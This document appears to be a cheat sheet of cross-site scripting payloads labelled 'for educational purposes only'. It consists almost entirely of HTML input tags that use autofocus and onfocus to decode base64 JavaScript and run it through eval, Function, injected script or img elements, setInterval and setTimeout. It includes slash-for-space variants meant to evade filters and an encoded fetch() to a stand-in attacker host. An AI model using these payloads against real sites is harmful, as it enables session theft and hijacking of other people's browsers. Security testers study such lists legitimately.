<h1>Miscellaneous XSS Payloads - FOR EDUCATIONAL PURPOSES ONLY</h1>

<h2>Input Tags</h2>


```<input autofocus onfocus="eval(atob(this.id))" id="BASE64-ENCODED-JAVASCRIPT">```

```<input autofocus onfocus="Function(atob(this.id))()" id="BASE64-ENCODED-JAVASCRIPT">```


[REPLACE SPACES WITH /]

Replacing spaces with / in HTML might work because most browser's have error recovery. These payloads work in Mozilla, but it depends on how the browser handles error recovery.

```<input/autofocus/onfocus="eval(atob(this.id))"/id="BASE64-ENCODED-JAVASCRIPT">```

```<input/autofocus/onfocus="Function(atob(this.id))()"/id="BASE64-ENCODED-JAVASCRIPT">```

[EXAMPLE]

<b>fetch('http://myfakeattackerserver-do-not-interact-with-this-website.com')</b>

```<input/autofocus/onfocus="eval(atob(this.id))"/id="ZmV0Y2goJ2h0dHA6Ly9teWZha2VhdHRhY2tlcnNlcnZlci1kby1ub3QtaW50ZXJhY3Qtd2l0aC10aGlzLXdlYnNpdGUuY29tJyk">```

```<input/autofocus/onfocus="Function(atob(this.id))()"/id="ZmV0Y2goJ2h0dHA6Ly9teWZha2VhdHRhY2tlcnNlcnZlci1kby1ub3QtaW50ZXJhY3Qtd2l0aC10aGlzLXdlYnNpdGUuY29tJyk">```

<h2>script Element Creation</h2>

```<input/autofocus/onfocus="s=document.createElement('script');s.textContent=atob(this.id);document.body.appendChild(s)"/id="BASE64_ENCODED_JAVASCRIPT">```

<h2>img Element Creation</h2>

```<input/autofocus/onfocus="x=document.createElement('img');x.setAttribute('onerror',atob(this.id));x.src='x'"/id="BASE64_ENCODED_JAVASCRIPT">```

<h2>setInterval</h2>

```<input/autofocus/onfocus="setInterval(atob(this.id))"/id="BASE64-ENCODED-JAVASCRIPT">```


<h2>setTimeout - DANGEROUS AND LOUD</h2>

Using setTimeout works, but it causes endless execution of the javascript (tested on Firefox), so it should only be used when everything else is blocked. What I mean by endless exeuction is if you used setTimeout to alert(1) then the browser will possibly alert(1) endlessly

```<input/autofocus/onfocus="setTimeout(atob(this.id))"/id="BASE64-ENCODED-JAVASCRIPT">```
